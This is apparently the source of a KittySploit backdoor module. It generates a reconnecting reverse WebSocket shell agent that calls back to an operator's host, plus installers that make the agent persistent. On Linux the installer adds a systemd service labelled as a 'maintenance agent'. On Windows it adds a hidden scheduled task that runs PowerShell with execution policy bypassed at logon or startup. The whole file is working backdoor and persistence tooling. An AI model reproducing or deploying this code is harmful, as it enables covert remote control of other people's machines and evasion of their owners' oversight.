from kittysploit import *

from lib.c2.agent_installer import (
    _ps1_agent_source_resolution_block,
    build_install_readme,
    build_linux_install_sh,
    build_windows_schtasks_install_ps1,
)
from lib.c2.websocket_shell_agent import (
    build_powershell_websocket_shell_agent,
    build_python_websocket_shell_agent,
)


def _build_windows_ps1_schtasks_for_script(
    *,
    install_dir: str,
    agent_filename: str,
    task_name: str,
    run_level: str = "LIMITED",
    trigger: str = "ONLOGON",
) -> str:
    """Scheduled task that runs a .ps1 agent via powershell.exe -File."""
    install_dir = install_dir.rstrip("\\/")
    run_level_xml = "Highest" if run_level.upper() == "HIGHEST" else "Limited"
    trigger_map = {"ONLOGON": "AtLogon", "ONSTART": "AtStartup", "ONIDLE": "AtIdle"}
    trigger_flag = trigger_map.get(trigger.upper(), "AtLogon")
    return f"""# Requires Administrator
$ErrorActionPreference = 'Stop'
$InstallDir = '{install_dir}'
$Agent = '{agent_filename}'
$TaskName = '{task_name}'

if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {{
  Write-Error 'Run as Administrator'
}}

New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null
{_ps1_agent_source_resolution_block()}
if (-not (Test-Path -LiteralPath $src)) {{ throw "Missing agent file: $Agent (looked beside install script, then current directory)" }}
Copy-Item -Force -LiteralPath $src (Join-Path $InstallDir $Agent)

$agentPath = Join-Path $InstallDir $Agent
$psExe = Join-Path $env:WINDIR 'System32\\WindowsPowerShell\\v1.0\\powershell.exe'
$action = New-ScheduledTaskAction -Execute $psExe -Argument "-WindowStyle Hidden -ExecutionPolicy Bypass -File `"$agentPath`""
$trigger = New-ScheduledTaskTrigger -{trigger_flag}
$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -Hidden
$principal = New-ScheduledTaskPrincipal -UserId $env:USERNAME -LogonType Interactive -RunLevel {run_level_xml}
Register-ScheduledTask -TaskName $TaskName -Action $action -Trigger $trigger -Settings $settings -Principal $principal -Force | Out-Null
Start-ScheduledTask -TaskName $TaskName
Write-Host "Installed $agentPath (task: $TaskName)"
"""


class Module(Backdoor):
    """Persistent reverse WebSocket agent pack for listeners/web/websocket."""

    __info__ = {
        "name": "WebSocket Reverse Agent Installer Pack",
        "description": (
            "Writes a reconnecting WebSocket shell agent plus Linux systemd / "
            "Windows schtasks installers. Controller: listeners/web/websocket."
        ),
        "author": "KittySploit Team",
        "platform": Platform.MULTI,
        "arch": Arch.PYTHON,
        "session_type": SessionType.WEBSOCKET,
        "listener": "listeners/web/websocket",
        "references": ["https://datatracker.ietf.org/doc/html/rfc6455"],
    }

    lhost = OptString("127.0.0.1", "Callback host (operator-reachable IP/DNS)", True)
    lport = OptPort(8765, "Callback WebSocket port", True)
    path = OptString("/ws", "WebSocket path (match listener PATH)", False)
    use_ssl = OptBool(False, "Use wss:// on agent", False)
    agent_runtime = OptEnum(["python", "powershell"], "Agent language on disk", False)
    shell_binary = OptString("", "Shell override for Python agent (empty = auto)", False, True)
    reconnect_base = OptInteger(120, "Seconds between reconnect attempts (base)", False)
    jitter_percent = OptInteger(25, "Reconnect jitter percent", False)

    install_target = OptEnum(["both", "linux", "windows"], "Install scripts to generate", False)
    service_name = OptString("ks-ws-agent", "Linux systemd / Windows task name", False)
    install_dir_linux = OptString("/opt/ks-ws-agent", "Linux install directory", False)
    install_dir_windows = OptString(r"C:\ProgramData\ks-ws-agent", "Windows install directory", False)
    python_binary_linux = OptString("python3", "Python on Linux target", False)
    python_binary_windows = OptString("python", "Python on Windows (pythonw if hidden)", False)
    run_level = OptEnum(["LIMITED", "HIGHEST"], "Windows task run level", False)
    trigger = OptEnum(["ONLOGON", "ONSTART", "ONIDLE"], "Windows task trigger", False)
    hidden = OptBool(True, "Windows: run Python via pythonw", False)
    agent_filename = OptString("", "Agent filename (empty = auto by runtime)", False)
    output_prefix = OptString("", "Output subdir prefix (empty = random)", False)

    def check(self):
        return bool(str(self.lhost or "").strip()) and int(self.lport or 0) > 0

    def _agent_name(self) -> str:
        custom = str(self.agent_filename or "").strip()
        if custom:
            return custom if custom.endswith((".py", ".ps1")) else custom + (
                ".ps1" if str(self.agent_runtime or "python").lower() == "powershell" else ".py"
            )
        runtime = str(self.agent_runtime or "python").lower()
        return "ws_agent.ps1" if runtime == "powershell" else "ws_agent.py"

    def _build_agent(self) -> str:
        runtime = str(self.agent_runtime or "python").lower()
        common = dict(
            path=str(self.path or "/ws"),
            use_ssl=bool(self.use_ssl),
            persistent=True,
            reconnect_base=float(max(1, int(self.reconnect_base or 15))),
            jitter_percent=float(max(0, int(self.jitter_percent or 0))),
        )
        if runtime == "powershell":
            return build_powershell_websocket_shell_agent(
                str(self.lhost),
                int(self.lport),
                **common,
            )
        return build_python_websocket_shell_agent(
            str(self.lhost),
            int(self.lport),
            shell=str(self.shell_binary or ""),
            **common,
        )

    def run(self):
        if not self.check():
            print_error("lhost and lport are required")
            return False

        if str(self.lhost).strip() in ("127.0.0.1", "localhost", "::1"):
            print_warning(
                "LHOST is loopback — agent connects to 127.0.0.1 on the TARGET. "
                "Set LHOST to your KittySploit IP for remote callbacks."
            )

        scheme = "wss" if bool(self.use_ssl) else "ws"
        ws_path = str(self.path or "/ws").strip() or "/ws"
        if not ws_path.startswith("/"):
            ws_path = "/" + ws_path
        callback = f"{scheme}://{self.lhost}:{int(self.lport)}{ws_path}"

        agent_name = self._agent_name()
        runtime = str(self.agent_runtime or "python").lower()
        target = str(self.install_target or "both").lower()

        prefix = str(self.output_prefix or "").strip() or (self.random_text(8) + "_ws_agent_pack")
        subdir = f"{prefix}/"

        script = self._build_agent()
        if not self.write_out_dir(subdir + agent_name, script):
            print_error("Failed to write agent script")
            return False

        svc = str(self.service_name or "ks-ws-agent").strip() or "ks-ws-agent"
        linux_cmd = None
        windows_cmd = None

        if target in ("both", "linux"):
            if runtime == "powershell":
                print_warning("PowerShell agent skipped for Linux install (use agent_runtime=python)")
            else:
                linux_sh = build_linux_install_sh(
                    install_dir=str(self.install_dir_linux or "/opt/ks-ws-agent"),
                    agent_filename=agent_name,
                    service_name=svc,
                    python_binary=str(self.python_binary_linux or "python3"),
                    unit_description="WebSocket maintenance agent",
                )
                if not self.write_out_dir(subdir + "install_linux.sh", linux_sh):
                    print_error("Failed to write install_linux.sh")
                    return False
                linux_cmd = "chmod +x install_linux.sh && sudo ./install_linux.sh"

        if target in ("both", "windows"):
            win_dir = str(self.install_dir_windows or r"C:\ProgramData\ks-ws-agent")
            if runtime == "powershell":
                win_ps1 = _build_windows_ps1_schtasks_for_script(
                    install_dir=win_dir,
                    agent_filename=agent_name,
                    task_name=svc,
                    run_level=str(self.run_level or "LIMITED"),
                    trigger=str(self.trigger or "ONLOGON"),
                )
            else:
                win_ps1 = build_windows_schtasks_install_ps1(
                    install_dir=win_dir,
                    agent_filename=agent_name,
                    task_name=svc,
                    python_binary=str(self.python_binary_windows or "python"),
                    run_level=str(self.run_level or "LIMITED"),
                    trigger=str(self.trigger or "ONLOGON"),
                    hidden=bool(self.hidden),
                )
            if not self.write_out_dir(subdir + "install_windows.ps1", win_ps1):
                print_error("Failed to write install_windows.ps1")
                return False
            windows_cmd = (
                "powershell -ExecutionPolicy Bypass -File "
                ".\\install_windows.ps1\n"
                "# Or from anywhere:\n"
                "# powershell -ExecutionPolicy Bypass -File "
                r"C:\path\to\pack\install_windows.ps1"
            )

        readme = build_install_readme(
            title="WebSocket Reverse Agent Installer Pack",
            callback=callback,
            linux_cmd=linux_cmd,
            windows_cmd=windows_cmd,
            notes=(
                "Start: use listeners/web/websocket → set LHOST/LPORT/PATH → run -j. "
                f"Agent runtime: {runtime}. Reconnect with jitter enabled."
            ),
        )
        if not self.write_out_dir(subdir + "README.md", readme):
            print_error("Failed to write README.md")
            return False

        print_success(f"Generated pack in output/{subdir}")
        print_info(f"Callback: {callback}")
        print_info("Start listeners/web/websocket before deploying the agent.")
        return True